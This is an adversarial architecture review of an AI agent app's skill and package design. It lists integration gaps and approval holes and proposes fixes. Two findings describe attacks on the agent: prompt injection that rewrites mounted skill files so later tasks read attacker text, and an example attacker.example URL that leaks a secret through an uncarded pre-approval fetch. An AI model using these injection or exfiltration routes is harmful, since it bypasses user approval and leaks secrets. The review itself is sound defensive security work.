---
type: architecture-review
lens: adversary
scope: update 2026-12-09 (skill replan: AD-5 table, AD-14, AD-15, AD-18, AD-20, AD-21, AD-25, AD-27, AD-28, diagrams, Deferred)
target: _bmad-output/initiative-lumynoid/architecture-lumynoid/architecture-lumynoid.md (working tree, uncommitted)
units: Epic 6 stories 6.12-6.18 (tickets.toml, commit f6da4ec); existing code in :core, :data, :userland, :app
created: '2026-12-09'
verdict: needs-amendment
---

# Adversarial review: skill replan (2026-12-09)

## Verdict

The update removes the isolated runtime cleanly. AD-14, AD-15 and AD-20 now agree on one PRoot path with no isolation, and none of the changed ADs still requires `skill_run`, `SkillPolicy` or skill accounts. But the replan adds three new shared things, and the spine never gives any of them a single shape or a single owner:

- the skill folder, which is both a stored revision and a writable mount;
- the install action, which has a UI path, a model path, and a download that happens before the card;
- the workspace scope, which now has two roots behind one bare string ID.

On top of that, AD-28 calls pip/npm global installs "mutations" but keeps a staleness check that cannot see them. **Four High holes and five Medium ones.** H1 and H2 have to be closed before 6.13 starts, because 6.13 is the tracer that sets the store layout and the install card shape for 6.14 and 6.15. H3 has to be closed before 6.18, and H4 before 6.17.

## Method

Same as the earlier adversary passes. Two builders who never talk each read the spine literally and make the cheapest choice it allows. A pair counts only if both choices obey every AD and the result still fails to integrate, corrupts shared data, or leaves an approval hole. Where existing code already fixes one side of a pair, the pair is "story vs code" and cites the file. Fixes are worded as Rule text in Indonesian, ready to paste. I did not edit the spine.

Severity:
- **High:** the units do not integrate, persisted data diverges, or something gets past a card.
- **Medium:** rework, or a narrow hole.
- **Low:** wording or residue.

## Findings at a glance

| # | Sev | Pair | Clauses exploited | Minimal fix |
| --- | --- | --- | --- | --- |
| H1 | High | 6.13 store vs 6.13 mount / scripts vs `skill_read` | AD-5 (owner of "folder skill"), AD-21 (writable mount, "pasang ulang memulihkannya"), AD-20 | Split an immutable revision store (skill owner, never mounted) from a disposable working copy (`:userland`) |
| H2 | High | 6.14 `skill_install` tool vs the existing `TaskRunner.submitSkillInstall` / Skills screen | AD-21 (inspection "sebelum kartu"), AD-23 (`SkillInstallPort`), AD-7 (`assess` reads only args), AD-9 | Two steps, inspect then install, on one plan record; the inspection fetch follows AD-9 |
| H3 | High | 6.18 global pip/npm vs 9.9 plan staleness, and vs `shell_package_run` | AD-28 ("satu-satunya mutasi", "keadaan lingkungan"), AD-20 (writable root) | Typed package identity `(ekosistem, nama)`, a state digest that covers every ecosystem, and app-fixed install prefixes |
| H4 | High | 6.17 temporary workspace vs the existing `ToolContext.workspaceId: String?` / `WorkspacePreview` / adoption | AD-27, AD-18, AD-23, AD-5 | A typed `WorkspaceScope` from runner to tool to event to preview; chat delete gets a recorded, repeatable cleanup |
| M1 | Med | 6.13 Pinned instructions vs 6.14/6.15 marketplace installs vs existing 4,096-char cap | AD-13, AD-21, Deferred | Pinned holds only a bounded index; the SKILL.md body is read on demand from the owner copy |
| M2 | Med | 6.12 cleanup vs 6.12 "old chats open" | AD-7 (FINANCIAL), Conventions FINANCIAL, AD-19 | FINANCIAL stays as a persisted value with no v1 producer |
| M3 | Med | 6.14 skills.sh query vs Epic 5 query rule | AD-9 ("hanya ke backend yang dikonfigurasi"), AD-21 | Name skills.sh as a fixed resolver destination with its own query card |
| M4 | Med | 6.18 per-project pip/npm vs 6.13 skill scripts in `/skills/<id>` | AD-28, AD-21, AD-14 (`env`) | App-fixed project prefixes and `PATH`/`PYTHONPATH`/`NODE_PATH`; `/skills` is never an install target |
| M5 | Med | 6.17 temporary workspace vs AD-16 plain-chat schedules | AD-16, AD-27 | Say which workspace a scheduled run from a plain chat uses |
| L1 | Low | module graph vs settings.gradle.kts | Paradigm table, AD-1, AD-5, source tree, AD-15 | Drop or annotate `:skills` and `:web` |
| L2 | Low | AD-27 "tidak terlihat" vs AD-20 "menjangkau workspace lain" | AD-27, AD-20 | Say "lewat tool app" |

---

## H1 — The skill folder has two writers and no pristine copy

**Clauses.**
- AD-5 gives "InstalledSkill (revisi, manifest, salinan `SKILL.md`, folder skill)" to `:core` SkillCatalog + `:data`.
- AD-21 mounts "folder revisi" into PRoot at `/skills/<id>` with write access.
- AD-20 says a program "dapat menjangkau … folder skill".
- AD-21 also says that changes made there "tidak mengubah … revisi tercatat; pasang ulang revisi memulihkannya".
- 6.13's description still says "terlihat baca-saja di PRoot", which contradicts AD-21.

**Pair A, inside 6.13.**
- Builder A stores the approved folder under `:data` and lets `:userland` bind that same directory to `/skills/<id>`. That is the cheapest choice, because AD-21 says "folder revisi di-mount".
- Builder B writes `skill_read` to verify each file against the manifest, because the revision is "diidentifikasi oleh digest manifest".
- The first Python skill script that runs writes `__pycache__/` into `/skills/<id>/scripts`, and a Node skill writes `node_modules/` there.
- From then on the stored folder no longer matches its manifest. B's `skill_read` either refuses every file, or skips the check, and then the digest binds nothing.
- Both builders obeyed AD-21 as written.

**Pair B, persistent injection.**
- AD-21's Prevents line claims that the rule stops "prompt injection menulis ulang instruksi skill sehingga bertahan ke tugas berikutnya". The Rule only protects `SKILL.md` as pinned context.
- An injected task can run an approved `shell_package_run` that rewrites `/skills/<id>/references/*.md` or `scripts/*.py`.
- Every later task that follows SKILL.md's "read references/x.md" then gets the attacker's text, as READ_ONLY data with no card.
- `skill_read("SKILL.md")` from the folder also returns the tampered body, which defeats the hashed copy.

**Pair C, restore.**
- "Pasang ulang revisi memulihkannya" assumes pristine bytes exist somewhere. If the mount is the store, nothing pristine is left.
- Re-installing then means downloading again, which AD-21's first bullet makes a new card ("artefak yang diunduh ulang … butuh kartu baru").
- For a local zip the user may no longer have, re-installing is impossible.

**Fix (replaces AD-21's mount bullet; adds a row to AD-5):**

> - Pemilik skill menyimpan revisi yang disetujui sebagai salinan tak berubah: file folder beserta manifest (path, ukuran, sha256 per file). Salinan ini tidak pernah di-mount ke PRoot dan hanya ditulis saat pemasangan dan penghapusan.
> - Saat userland dinyalakan, `:userland` membangun salinan kerja tiap skill aktif dari salinan tak berubah dan me-mount-nya di `/skills/<id>` dengan akses tulis. Salinan kerja milik `:userland`, boleh berubah, dan dibuang saat userland dimatikan (AD-14). Perubahan di sana tidak pernah kembali ke salinan tak berubah.
> - `skill_read` membaca hanya dari salinan tak berubah dan menolak file yang hash-nya tidak cocok dengan manifest. "Pasang ulang memulihkan" berarti membangun ulang salinan kerja, bukan mengunduh lagi.

AD-5 row: `Salinan kerja skill di /skills (sekali pakai per userland)` → `:userland`.

Also align 6.13's "baca-saja" text with whichever mount mode the owner keeps.

---

## H2 — Two install paths, and a network fetch before any card

**Clauses.**
- AD-21: "Pemasangan hanya lewat `SkillInstallPort` … Pengguna memulainya dari layar Skills, atau agent mengusulkannya lewat tool `skill_install`; tool itu hanya menghasilkan kartu".
- AD-21: "Sebelum kartu, installer memeriksa batas ukuran …", and the card shows "sumber, revisi, dan isi folder".
- AD-7: "`assess(args)` … kode deterministik yang hanya membaca args dan state app".
- AD-23 lists `SkillInstallPort` as a UI write port.

**Existing code.**
- `TaskRunner.submitSkillInstall` (`core/.../TaskRunner.kt:233`) queues a separate task with `limit = 0` and an empty `UserMessage`. It appends an `auditOnly` `ToolCallRequested` whose key comes from `installDescription(artifact)`.
- `registryFor` deliberately strips `skill_install` from the model registry (`TaskRunner.kt:931-934`).

**Pair.**
- 6.14 adds `skill_install` as an ordinary model tool. It is `PERSISTENT` in `assess`, and `execute()` downloads the artifact and calls `SkillCatalog.install`. That is the standard AD-6/AD-7 shape.
- But `assess` only sees the URL, so the card cannot show "revisi dan isi folder". To show them, 6.14 has to download inside `assess`, which AD-7 forbids, or download in a pre-card step that has no risk class at all.
- 6.13, which keeps the Skills-screen path, extends `submitSkillInstall`. Its card is built from the already-inspected artifact.
- The result: two install mutations with different card keys, different audit shapes (a separate task vs a call inside the model task), and two places where "same revision" is decided. That is exactly what AD-21's Prevents line says it rules out.

**Approval hole.**
- The pre-card fetch takes a model-supplied locator, e.g. `https://attacker.example/x.zip?d=<secret>`.
- AD-9 classifies any URL that the user did not type and `web_search` did not return as `EGRESS`. AD-21 does not say its inspection fetch follows AD-9.
- 6.14's verify line ("Link folder GitHub tidak mengirim query", with no fetch card) invites an uncarded fetch.
- So injected text can make the app fetch an attacker URL before any card appears.

**Fix (replaces AD-21's second bullet; mirrors the AD-28 plan → install pattern):**

> - Pemasangan dua langkah pada satu rekaman rencana milik pemilik skill. (1) `skill_install_plan(locator)` mengunduh dan memeriksa artefak ke staging, lalu menghasilkan rencana yang mengikat sumber konkret dan digest manifest. Unduhan ini dinilai seperti AD-9: `READ_ONLY` hanya bila locator persis sama dengan yang diketik pengguna atau yang dikembalikan resolver (skills.sh, marketplace) dalam tugas yang sama, dan hostnya termasuk sumber konkret AD-21; selain itu `EGRESS`. (2) `skill_install(planDigest)` berkelas `PERSISTENT`, dengan kartu dari rencana tersimpan. Saat dieksekusi, ia memasang tepat digest itu lewat `SkillInstallPort`.
> - Layar Skills memakai rencana dan kartu yang sama lewat `TaskRunner` (AD-23), bukan jalur kedua. Satu key kartu (`card.skill.install`) untuk keduanya.

---

## H3 — The shared package environment changes outside its only mutation path

**Clauses.**
- AD-28: "Pasang dan hapus adalah satu-satunya mutasi … mutasi menolak rencana yang keadaan lingkungannya sudah berubah".
- AD-28 (new): "Paket pip dan npm global adalah mutasi lingkungan ini dengan aturan yang sama … per proyek … eksekusi biasa berkartu".
- AD-20: the program runs with no isolation.

**Existing code.**
- `PackagePlans.kt:98`: the plan state is the "SHA-256 of the target's `var/lib/dpkg/status`".
- `PackageRun.kt:158-170`: `shell_package_run` runs with the shared environment as its writable guest root.
- Remove plans use `dpkg --purge`. `ROOT_REQUESTED` stores bare apt names.

**Pair A, stale plans.**
- 6.18 adds a global pip install through the stage/commit path. It writes `/usr/local/lib/python3*/dist-packages`, and `dpkg/status` does not change.
- An apt or pip plan made before that install still matches the "keadaan lingkungan", so the stale-plan rule binds nothing for pip/npm.
- Separately, the agent runs `shell_package_run npm install -g x` or `pip install x` (an "ordinary run" under AD-28) and changes `/usr/local` live. That skips the lock-ordered plan, the atomic stage and the removal card.

**Pair B, identity.**
- 6.18 records global pip packages in the same requested-name list as apt.
- `shell_package_remove_plan(name="requests")` is then ambiguous between Debian `python3-requests` and pip `requests`.
- Removing Debian `python3` breaks every global pip package, but the 9.10 removal card only lists dpkg dependents. AD-28 requires "kartunya menampilkan semua paket yang ikut terhapus".

**Pair C, the plan doesn't bind the install.**
- 6.18 plans with `pip install --dry-run --report`, which records the full resolution.
- The install then runs `pip install name==ver`, which resolves transitive dependencies again.
- What lands differs from the card, although AD-28 says "Rencana mengikat paket, versi, sumber".

**Fix (adds to AD-28):**

> - Identitas paket adalah `(ekosistem ∈ {deb, pip, npm}, nama)`. Rencana, daftar paket diminta, dan kartu hapus memakai identitas ini.
> - Keadaan lingkungan yang diikat rencana adalah digest gabungan status dpkg dan catatan paket global pip dan npm di `/usr/local`. Rencana pip/npm mengikat resolusi lengkap (nama, versi, hash artefak) dan dipasang dari resolusi itu tanpa resolve ulang. Kartu hapus paket deb mencantumkan paket pip/npm global yang kehilangan interpreternya.
> - Eksekusi biasa berjalan dengan env buatan app yang mengarahkan instalasi default pip/npm ke prefix workspace (M4). Instalasi ke `/usr/local` di luar tool pasang tidak didukung dan tidak dicatat; tool pasang dan hapus menghitung ulang keadaan dari isi lingkungan, bukan dari catatan app saja.

---

## H4 — One bare string names two workspace roots

**Clauses.**
- AD-27 (new): the temporary workspace of a plain chat lives "di root yang terpisah dari `workspaces/<conversationId>` Epic 2 (agar tidak memicu adopsi Project)".
- AD-27 also says adopted Projects use "`<conversationId>` sebagai ID workspace lama".
- AD-18 resolves a preview "dari workspace sementara milik chat biasa itu".
- Deferred leaves the root and folder name to 6.17.

**Existing code.**
- `ToolContext.workspaceId: String?` and `ConversationWorkspace.Plain` (no ID) are in `core/.../Ports.kt:198`.
- `CodingWorkspace(root).directory(id)` has a single root.
- `WorkspacePreview(context, workspaceId: String)` resolves by ID alone.
- `events.createTask(…, workspaceId)` persists the string.

**Pair.**
- 6.17 picks the cheapest ID for the temporary workspace: `conversationId`. It sets `ToolContext.workspaceId = conversationId` so the existing `requiresWorkspace` gate lets package tools through.
- The existing `CodingWorkspace`, `PackageRunTool` and `WorkspacePreview` resolve that ID under `workspaces/`. That is the Epic 2 root, and a non-empty `workspaces/<conversationId>` is exactly what adoption reads as "make a Project".
- If 6.17 instead uses a second `CodingWorkspace(scratchRoot)`, the persisted task row still holds a bare string. For a Project adopted from that same chat, a later preview or deletion idle-check cannot tell `Project(<conversationId>)` from `Chat(<conversationId>)`.
- Each side obeys AD-27. Integrated, they read the wrong tree.

**Deletion.**
- AD-27 now says the temporary workspace is "dihapus bersama chat lewat gerbang serial", and AD-5 gives the workspace to `:userland`.
- `ConversationPort` (impl `:data`) cannot call `:userland`, because adapters do not depend on each other.
- Unlike `ProjectPort.delete`, chat deletion has no `DELETING` record. A crash after the rows are gone leaves an orphaned directory that no record points to.

**Fix (adds to AD-27):**

> - Scope workspace bertipe `WorkspaceScope = Project(workspaceId) | ChatScratch(conversationId)`, ditentukan runner saat penerimaan tugas. Scope ini dibawa di `ToolContext`, disimpan di rekaman tugas dan event artefak, dan dipakai preview (AD-18). `:userland` memetakan tiap jenis ke root-nya sendiri. ID string saja tidak pernah menjadi alamat workspace.
> - Hapus chat biasa menjalankan dua langkah di dalam gerbang serial. Pertama catat penghapusan, lalu `:userland` menghapus workspace sementara lewat port di `:core`, dan baru setelah itu data chat dihapus. Langkah ini dapat diulang. Saat start, workspace sementara tanpa percakapan hidup disapu.

---

## Medium

### M1 — Pinned skill instructions have no total budget (AD-13, AD-21, Deferred)

- AD-21 pins each active skill's `SKILL.md` "dalam budget per skill". AD-13 puts "instruksi skill aktif" in `Pinned`. The Deferred row sets only a per-skill size, in 6.13.
- 6.15 makes it a few taps to install a dozen skills from one marketplace. Every request then carries all of their bodies, against C11's free-tier budget.
- The existing per-skill cap (`SkillCatalog.kt:41`, `MAX_INSTRUCTION_CHARS = 4_096`, applied at parse) rejects many real public skills at install.
- The pair: 6.13 keeps the cap and refuses the skill, while 6.14 tests "satu skill publik nyata" and fails.

**Fix:**

> `Pinned` hanya memuat indeks skill aktif (nama, deskripsi, path `/skills/<id>`) dengan budget total. Isi `SKILL.md` dibaca saat dibutuhkan lewat `skill_read` dari salinan tak berubah (H1), sebagai keluaran tool. Batas ukuran `SKILL.md` adalah batas folder, bukan batas konteks.

### M2 — FINANCIAL has no producer but is persisted (AD-7, Conventions, AD-19)

- `RiskAssessment` is serialized inside `ToolApproval` (`TaskEvent.kt:47`, `@SerialName("financial")`).
- 6.12's "hapus gerbang aksi keuangan 6.5" invites deleting the enum value.
- Old events would then fail to decode. That breaks 6.12's own verify line ("chat lama dengan … aksi keuangan terbuka tanpa crash"), and AD-19 only covers unknown subtypes, not unknown enum values.

**Fix:**

> AD-7: `FINANCIAL` tetap sebagai nilai tersimpan; v1 tidak punya tool yang menghasilkannya. Konvensi format jumlah `FINANCIAL` hanya berlaku bila produser baru ditambah lewat perubahan spine.

### M3 — skills.sh is not "the configured search backend" (AD-9 vs AD-21)

- AD-9: "Teks query `web_search` dikirim hanya ke backend pencarian yang dikonfigurasi". AD-21: the skills.sh query "mengikuti aturan persetujuan Epic 5".
- 6.14 can either route skills.sh through `SearchPort`, which makes it a selectable search backend, or call it directly, which is a second query path that AD-9 doesn't name.

**Fix (in AD-21):**

> Query nama skill dikirim hanya ke skills.sh sebagai tujuan tetap resolver skill, dengan kartu `EGRESS` yang menampilkan query dan tujuan. Fallback memakai `web_search` biasa.

### M4 — Per-project pip/npm and skill scripts can't find each other (AD-28, AD-21, AD-14)

- AD-28 says per-project installs go "ke workspace" without saying where. AD-14's `env` is unspecified.
- 6.18 installs into `/workspace/node_modules` or a `.venv`.
- A 6.13 skill script at `/skills/<id>/scripts/x.js` resolves `require()` from its own directory upward, never from `/workspace`.
- Or the agent runs `npm install` with cwd `/skills/<id>`. That lands in the (writable) skill folder, which under H1 is either corrupting or thrown away.

**Fix (in AD-28):**

> Prefix per proyek tetap buatan app: `/workspace/.lumynoid/pip` dan `/workspace/.lumynoid/npm`. `Userland.exec` selalu menyetel `PATH`, `PYTHONPATH`, dan `NODE_PATH` ke prefix itu, lalu ke `/usr/local`. `/skills` tidak pernah menjadi target instalasi.

### M5 — Plain-chat schedules and the temporary workspace (AD-16, AD-27)

- AD-16 gives every schedule its own result conversation, which stays "tanpa proyek" when the schedule was created from a plain chat. 6.17 says scheduled tasks "mengikuti aturan interaktif".
- Builder A gives each run the result conversation's own temporary workspace, which persists across runs because the conversation cannot be deleted while it is referenced.
- Builder B uses the originating chat's workspace, which can be deleted independently.

**Fix:** state in AD-16 that a scheduled run from a plain chat uses the result conversation's `ChatScratch`.

## Low

- **L1:**
  - The paradigm table and module graph still list `:skills` and `:web`. Neither is in `settings.gradle.kts`: web lives in `:app/web`, and the source tree now says skills live "di :core + :data + :app".
  - AD-15 still names `:web` as a decrypter.
  - The memlog says the SKILL.md copy is "milik :skills", while AD-5 says `:core` + `:data`.
  - A 6.14 builder could follow the graph and create `:skills` (allowed by AD-1), while 6.15 follows the source tree into `:app`. Then the resolvers have two homes.
  - Fix: annotate the graph and pin the HTTP resolvers to one module.
- **L2:**
  - AD-27 says the temporary workspace is "tidak terlihat dari chat atau proyek lain", but AD-20 says programs "dapat menjangkau … workspace lain".
  - Fix: add "lewat tool app" so 6.17's verify line is not read as an isolation promise.

## Checked and consistent

- AD-14, AD-15 and AD-20 agree on one PRoot path. No remaining rule requires `SKILL(id)`, `skill_run`, skill accounts, or a broker.
- AD-25 now matches AD-28: replacing the rootfs leaves both skills and the package environment untouched.
- AD-6 prefixes (`skill_`, `shell_`) cover the new tools.
- AD-22 still covers the "no automatic re-run" behaviour the removed transaction gate relied on.
- The deployment diagram reflects the new external sources. One caveat: pip/npm global traffic comes from inside PRoot, not from `APP`.
